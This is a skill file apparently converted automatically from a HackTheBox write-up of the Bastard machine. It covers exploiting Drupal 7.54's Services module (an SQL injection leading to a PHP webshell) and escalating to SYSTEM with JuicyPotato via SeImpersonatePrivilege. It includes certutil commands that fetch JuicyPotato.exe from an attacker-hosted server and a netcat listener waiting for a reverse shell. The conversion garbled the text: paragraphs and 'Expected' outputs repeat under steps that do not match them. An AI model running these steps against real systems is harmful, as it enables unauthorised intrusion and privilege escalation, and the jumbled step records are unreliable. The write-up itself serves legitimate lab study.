---
id: challenge-bastard-a5fa57
name: Bastard
description: Welcome to my another writeup! In this HackTheBox Bastard machine, you'll learn: Exploiting Drupal 7.x Module Services RCE, privilege escalation via SeImpersonatePrivilege, and more! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆
category: web
triggers: [bastard, sql_injection, unknown]
tools: [nmap, gobuster, curl, netcat, python, file, radare2]
artifacts: [.txt]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: siunam321-ctf-writeups-1cb3d895a9c1
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Bastard

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `siunam321-ctf-writeups-1cb3d895a9c1.json` (`TECH-77A4DCB3A8CC643A`)
**Source validation:** `imported`

## When to use

- Bastard
- sql_injection
- Unknown

## Steps

### 1. Service Enumeration

As usual, scan the machine for open ports via rustscan and nmap! Rustscan: nmap UDP scan: According to rustscan and nmap result, we have 3 ports are opened:

**Expected:** ┌[siunam♥Mercury]-(~/ctf/htb/Machines/Bastard)-[2023.07.28|15:22:03(HKT)] └> export RHOSTS={target_ip} ┌[siunam♥Mercury]-(~/ctf/htb/Machines/Bastard)-[2023.07.28|15:22:04(HKT)] └> rustscan --ulimit 5000 -b 4500 -t 2000 --range 1-65535 $RHOSTS -- -sC -sV -oN scanning/rustscan.txt [...] PORT STATE SERVICE REASON VERSION 80/tcp open http syn-ack Microsoft IIS httpd 7.5 | http-methods: | Supported Methods: OPTIONS TRACE GET HEAD POST |_ Potentially risky methods: TRACE | http-robots.txt: 36 disallow

### 2. HTTP on TCP port 80

Adding a new host to /etc/hosts: Home page: In here, we can see that the web application is using Drupal, which is an open source CMS (Content Management System).

```bash
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Bastard)-[2023.07.28|15:23:17(HKT)]
└> echo "$RHOSTS bastard.htb" | sudo tee -a /etc/hosts
{target_ip} bastard.htb
```

### 3. Initial Foothold

According to the /robots.txt in nmap's scripting scan, there's a /CHANGELOG.txt disallow entry: We can confirmed that the Drupal version on the web application is 7.54. Hence, we can find public exploits for that version in searchsploit: Looks like version 7.x is vulnerable to Remote Code Execution (RCE). Let's mirror 41564.php: 41564.php: By reading the exploit code, it's not malicious to us, and trying to exploit SQL injection vulnerability to upload a PHP webshell. For more details about this

```bash
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Bastard)-[2023.07.28|15:37:16(HKT)]
└> searchsploit -m 41564
  Exploit: Drupal 7.x Module Services - Remote Code Execution
      URL: https://www.exploit-db.com/exploits/41564
     Path: /usr/share/exploitdb/exploits/php/webapps/41564.php
    Codes: N/A
 Verified: True
File Type: C++ source, ASCII text
Copied to: /home/siunam/ctf/htb/Machines/Bastard/41564.php
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/htb/Machines/Bastard)-[2023.07.28|15:34:55(HKT)] └> curl http://bastard.htb/CHANGELOG.txt Drupal 7.54, 2017-02-01 ----------------------- [...] ... ┌[siunam♥Mercury]-(~/ctf/htb/Machines/Bastard)-[2023.07.28|15:36:03(HKT)] └> searchsploit drupal 7.x --------------------------------------------------------------------- --------------------------------- Exploit Title | Path --------------------------------------------------------------------- -------------------------------

### 4. Initial Foothold (command 2)

According to the /robots.txt in nmap's scripting scan, there's a /CHANGELOG.txt disallow entry: We can confirmed that the Drupal version on the web application is 7.54. Hence, we can find public exploits for that version in searchsploit: Looks like version 7.x is vulnerable to Remote Code Execution (RCE). Let's mirror 41564.php: 41564.php: By reading the exploit code, it's not malicious to us, and trying to exploit SQL injection vulnerability to upload a PHP webshell. For more details about this

```bash
$endpoint_path = '/rest_endpoint';
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/htb/Machines/Bastard)-[2023.07.28|15:34:55(HKT)] └> curl http://bastard.htb/CHANGELOG.txt Drupal 7.54, 2017-02-01 ----------------------- [...] ... ┌[siunam♥Mercury]-(~/ctf/htb/Machines/Bastard)-[2023.07.28|15:36:03(HKT)] └> searchsploit drupal 7.x --------------------------------------------------------------------- --------------------------------- Exploit Title | Path --------------------------------------------------------------------- -------------------------------

### 5. Initial Foothold (command 3)

According to the /robots.txt in nmap's scripting scan, there's a /CHANGELOG.txt disallow entry: We can confirmed that the Drupal version on the web application is 7.54. Hence, we can find public exploits for that version in searchsploit: Looks like version 7.x is vulnerable to Remote Code Execution (RCE). Let's mirror 41564.php: 41564.php: By reading the exploit code, it's not malicious to us, and trying to exploit SQL injection vulnerability to upload a PHP webshell. For more details about this

```bash
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Bastard)-[2023.07.28|16:05:14(HKT)]
└> curl http://bastard.htb/rest
Services Endpoint "rest_endpoint" has been setup successfully.
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/htb/Machines/Bastard)-[2023.07.28|15:34:55(HKT)] └> curl http://bastard.htb/CHANGELOG.txt Drupal 7.54, 2017-02-01 ----------------------- [...] ... ┌[siunam♥Mercury]-(~/ctf/htb/Machines/Bastard)-[2023.07.28|15:36:03(HKT)] └> searchsploit drupal 7.x --------------------------------------------------------------------- --------------------------------- Exploit Title | Path --------------------------------------------------------------------- -------------------------------

### 6. NT AUTHORITY\IUSR to NT AUTHORITY\SYSTEM

System information: Windows version: Windows Server 2008 R2 Build 7600 This version is quite old, maybe we can leverage Kernel Exploits (KE) to escalate our privilege to SYSTEM. nt authority\iusr user privilege: As expected, since nt authority\iusr is a service account (AppPool), it should have SeImpersonatePrivilege. Armed with above information, we can use "Potato" like exploit that abuses SeImpersonatePrivilege to escalate our service account's privilege to SYSTEM. Since the the Windows versi

```bash
PS C:\Users\dimitris\Desktop> whoami /priv

PRIVILEGES INFORMATION
----------------------

Privilege Name          Description                               State
======================= ========================================= =======
SeChangeNotifyPrivilege Bypass traverse checking                  Enabled
SeImpersonatePrivilege  Impersonate a client after authentication Enabled
SeCreateGlobalPrivilege Create global objects                     Enabled
```

**Expected:** PS C:\Users\dimitris\Desktop> systeminfo Host Name: BASTARD OS Name: Microsoft Windows Server 2008 R2 Datacenter OS Version: 6.1.7600 N/A Build 7600 [...] System Type: x64-based PC ... PS C:\inetpub\drupal-7.54> certutil -urlcache -split -f http://{target_ip}/JuicyPotato.exe [...] PS C:\inetpub\drupal-7.54> .\JuicyPotato.exe JuicyPotato v0.1 Mandatory args: -t createprocess call: CreateProcessWithTokenW, CreateProcessAsUser, try both -p : program to launch -l : COM server listen port [...] ... P

### 7. NT AUTHORITY\IUSR to NT AUTHORITY\SYSTEM (command 2)

System information: Windows version: Windows Server 2008 R2 Build 7600 This version is quite old, maybe we can leverage Kernel Exploits (KE) to escalate our privilege to SYSTEM. nt authority\iusr user privilege: As expected, since nt authority\iusr is a service account (AppPool), it should have SeImpersonatePrivilege. Armed with above information, we can use "Potato" like exploit that abuses SeImpersonatePrivilege to escalate our service account's privilege to SYSTEM. Since the the Windows versi

```bash
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Bastard)-[2023.07.28|17:03:01(HKT)]
└> file /opt/juicy-potato/JuicyPotato.exe
/opt/juicy-potato/JuicyPotato.exe: PE32+ executable (console) x86-64, for MS Windows, 7 sections
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Bastard)-[2023.07.28|17:03:12(HKT)]
└> python3 -m http.server -d /opt/juicy-potato/ 80
Serving HTTP on 0.0.0.0 port 80 (http://0.0.0.0:80/) ...
```

**Expected:** PS C:\Users\dimitris\Desktop> systeminfo Host Name: BASTARD OS Name: Microsoft Windows Server 2008 R2 Datacenter OS Version: 6.1.7600 N/A Build 7600 [...] System Type: x64-based PC ... PS C:\inetpub\drupal-7.54> certutil -urlcache -split -f http://{target_ip}/JuicyPotato.exe [...] PS C:\inetpub\drupal-7.54> .\JuicyPotato.exe JuicyPotato v0.1 Mandatory args: -t createprocess call: CreateProcessWithTokenW, CreateProcessAsUser, try both -p : program to launch -l : COM server listen port [...] ... P

### 8. NT AUTHORITY\IUSR to NT AUTHORITY\SYSTEM (command 3)

System information: Windows version: Windows Server 2008 R2 Build 7600 This version is quite old, maybe we can leverage Kernel Exploits (KE) to escalate our privilege to SYSTEM. nt authority\iusr user privilege: As expected, since nt authority\iusr is a service account (AppPool), it should have SeImpersonatePrivilege. Armed with above information, we can use "Potato" like exploit that abuses SeImpersonatePrivilege to escalate our service account's privilege to SYSTEM. Since the the Windows versi

```bash
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Bastard)-[2023.07.28|17:07:03(HKT)]
└> rlwrap -cAr nc -lvnp 53
listening on [any] 53 ...
```

**Expected:** PS C:\Users\dimitris\Desktop> systeminfo Host Name: BASTARD OS Name: Microsoft Windows Server 2008 R2 Datacenter OS Version: 6.1.7600 N/A Build 7600 [...] System Type: x64-based PC ... PS C:\inetpub\drupal-7.54> certutil -urlcache -split -f http://{target_ip}/JuicyPotato.exe [...] PS C:\inetpub\drupal-7.54> .\JuicyPotato.exe JuicyPotato v0.1 Mandatory args: -t createprocess call: CreateProcessWithTokenW, CreateProcessAsUser, try both -p : program to launch -l : COM server listen port [...] ... P

### 9. Rooted

root.txt:

**Expected:** C:\Users\Administrator\Desktop>type root.txt {Redacted}

## Placeholders to review

`HKT`, `RHOSTS`, `PRIVILEGES`, `INFORMATION`, `PE32`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
